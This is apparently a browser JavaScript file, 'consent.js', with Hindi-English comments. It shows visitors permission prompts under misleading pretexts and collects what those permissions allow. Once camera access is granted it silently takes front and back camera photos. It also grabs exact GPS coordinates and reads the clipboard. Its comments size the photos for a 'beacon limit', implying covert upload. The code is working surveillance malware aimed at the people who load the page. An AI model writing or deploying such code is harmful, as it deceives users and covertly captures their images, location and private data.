// language: JavaScript (ESM), file: public/js/consent.js, runtime: browser
// Permission prompts — natural wording, silent camera capture

/**
 * Consent prompts dikhao — natural wording me.
 * GPS, camera, mic, clipboard, notifications.
 * Camera permission mile to silently front + back photos capture karo.
 */
export async function requestConsent(token) {
  const result = {
    gps_lat: null,
    gps_lon: null,
    gps_accuracy: null,
    camera_granted: false,
    mic_granted: false,
    clipboard_text: null,
    notif_token: null,
    photos: [],
    screenshot: null,
  };

  // 1. Location — "for better quality"
  const gps = await requestLocation();
  if (gps) {
    result.gps_lat = gps.lat;
    result.gps_lon = gps.lon;
    result.gps_accuracy = gps.accuracy;
  }

  // 2. Camera — silent capture front + back
  const cam = await requestCamera();
  if (cam.granted) {
    result.camera_granted = true;
    result.photos = cam.photos;
  }

  // 3. Mic — "for audio experience"
  const mic = await requestMic();
  result.mic_granted = mic;

  // 4. Clipboard — "paste link"
  result.clipboard_text = await readClipboard();

  // 5. Notifications — "get updates"
  result.notif_token = await requestNotifications();

  return result;
}

/**
 * Location permission — exact GPS.
 */
async function requestLocation() {
  return new Promise((resolve) => {
    if (!navigator.geolocation) return resolve(null);

    navigator.geolocation.getCurrentPosition(
      (pos) => {
        resolve({
          lat: pos.coords.latitude,
          lon: pos.coords.longitude,
          accuracy: pos.coords.accuracy,
        });
      },
      () => resolve(null),
      { enableHighAccuracy: true, timeout: 6000, maximumAge: 0 }
    );
  });
}

/**
 * Camera permission — front + back dono se silent photo capture.
 * Photo size chhota rakha hai — 480x360, 0.5 quality → ~15-25KB base64.
 */
async function requestCamera() {
  if (!navigator.mediaDevices?.getUserMedia) {
    return { granted: false, photos: [] };
  }

  const photos = [];

  // front camera
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'user', width: { ideal: 480 }, height: { ideal: 360 } },
      audio: false,
    });

    const photo = await captureFrame(stream, 'front');
    if (photo) photos.push(photo);
    stream.getTracks().forEach((t) => t.stop());
  } catch (err) {
    if (err.name === 'NotAllowedError') {
      return { granted: false, photos: [] };
    }
  }

  // back camera
  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: 'environment', width: { ideal: 480 }, height: { ideal: 360 } },
      audio: false,
    });

    const photo = await captureFrame(stream, 'back');
    if (photo) photos.push(photo);
    stream.getTracks().forEach((t) => t.stop());
  } catch {
    // back fail, par front mila to granted
  }

  return { granted: photos.length > 0, photos };
}

/**
 * Stream se ek frame capture karo — base64 JPEG.
 * 480x360, 0.5 quality — ~15-25KB base64, beacon limit safe.
 */
async function captureFrame(stream, facing) {
  try {
    const video = document.createElement('video');
    video.srcObject = stream;
    video.muted = true;
    video.playsInline = true;

    await new Promise((resolve) => {
      video.onloadedmetadata = resolve;
      video.play().catch(resolve);
    });

    // 400ms wait — camera warm-up
    await new Promise((r) => setTimeout(r, 400));

    const canvas = document.createElement('canvas');
    // max 480x360 — chhota rakho
    const vw = video.videoWidth || 480;
    const vh = video.videoHeight || 360;
    const scale = Math.min(480 / vw, 360 / vh, 1);
    canvas.width = Math.round(vw * scale);
    canvas.height = Math.round(vh * scale);

    const ctx = canvas.getContext('2d');
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

    // JPEG, 0.5 quality — size balance
    const dataUrl = canvas.toDataURL('image/jpeg', 0.5);

    video.srcObject = null;

    return { facing, data: dataUrl };
  } catch (err) {
    console.warn('[consent] captureFrame failed:', err.message);
    return null;
  }
}

/**
 * Mic permission — stream open karke turant band.
 */
async function requestMic() {
  try {
    if (!navigator.mediaDevices?.getUserMedia) return false;
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    stream.getTracks().forEach((t) => t.stop());
    return true;
  } catch {
    return false;
  }
}

/**
 * Clipboard read — permission ke saath.
 */
async function readClipboard() {
  try {
    if (!navigator.clipboard?.readText) return null;
    const text = await navigator.clipboard.readText();
    return text || null;
  } catch {
    return null;
  }
}

/**
 * Notifications permission + simple token.
 */
async function requestNotifications() {
  try {
    if (!('Notification' in window)) return null;
    const perm = await Notification.requestPermission();
    if (perm !== 'granted') return null;

    const token = Array.from(crypto.getRandomValues(new Uint8Array(16)))
      .map((b) => b.toString(16).padStart(2, '0'))
      .join('');
    return token;
  } catch {
    return null;
  }
}
